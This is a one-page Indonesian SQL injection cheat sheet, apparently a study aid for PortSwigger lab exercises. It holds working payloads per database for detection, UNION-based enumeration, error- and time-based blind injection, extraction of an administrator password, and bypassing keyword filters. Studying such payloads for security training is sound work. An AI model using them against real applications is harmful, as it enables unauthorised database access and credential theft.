# 💣 SQL Injection Cheat Sheet (Quick Recall)

Satu halaman untuk diingat ulang, bukan dibaca ulang. Isi per database.
Lihat juga: [PortSwigger SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

## Deteksi awal
| Tes | Tujuan |
|---|---|
| `'` | Lihat apakah muncul error / perubahan perilaku |
| `' OR '1'='1` | Bypass kondisi WHERE |
| `' AND '1'='2` | Pastikan ada kondisi TRUE/FALSE yang bisa dibedakan (blind) |

## Oracle
| Kebutuhan | Payload |
|---|---|
| Versi DB | `' UNION SELECT banner, NULL FROM v$version--` |
| List tabel | `' UNION SELECT table_name, NULL FROM all_tables--` |
| Error-based (force error jika TRUE) | `' AND (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)='`|
| String tanpa FROM | butuh `FROM dual` |

## MySQL
| Kebutuhan | Payload |
|---|---|
| Versi DB | `' UNION SELECT @@version, NULL--` |
| List tabel | `' UNION SELECT table_name, NULL FROM information_schema.tables--` |
| Time-based | `' AND (SELECT SLEEP(5) WHERE 1=1)--` |

## Microsoft SQL Server
| Kebutuhan | Payload |
|---|---|
| Versi DB | `' UNION SELECT @@version, NULL--` |
| Time-based | `'; WAITFOR DELAY '0:0:5'--` |

## PostgreSQL
| Kebutuhan | Payload |
|---|---|
| Versi DB | `' UNION SELECT version(), NULL--` |
| Time-based | `' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)--` |

## Blind SQLi — pola umum
```
' AND (SELECT SUBSTRING(password,{i},1) FROM users WHERE username='administrator')='{char}
```
- `i` = posisi karakter (mulai 1)
- `char` = karakter yang diuji
- Database beda → ganti `SUBSTRING` jadi `SUBSTR` (Oracle) dan sesuaikan comment style (`--` vs tanpa spasi setelahnya)

## Bypass filter (keyword blocking)
- Case variation: `UnIoN SeLeCt`
- Comment insertion: `UNI/**/ON SEL/**/ECT`
- Encoding (XML context): HTML entity decimal/hex (`&#85;&#78;...`) — lihat lab 16
- URL encoding untuk karakter yang diblokir di parameter GET

## Catatan ingatan cepat
- UNION attack perlu jumlah kolom yang sama + tipe data kompatibel → selalu tes jumlah kolom dulu (`ORDER BY n--` atau `UNION SELECT NULL,NULL...--`)
- Error-based = DB menampilkan pesan error ke response
- Blind-boolean = tidak ada error, tapi ada perbedaan output (ada/tidak teks tertentu)
- Blind-time = tidak ada perbedaan output sama sekali, hanya delay response
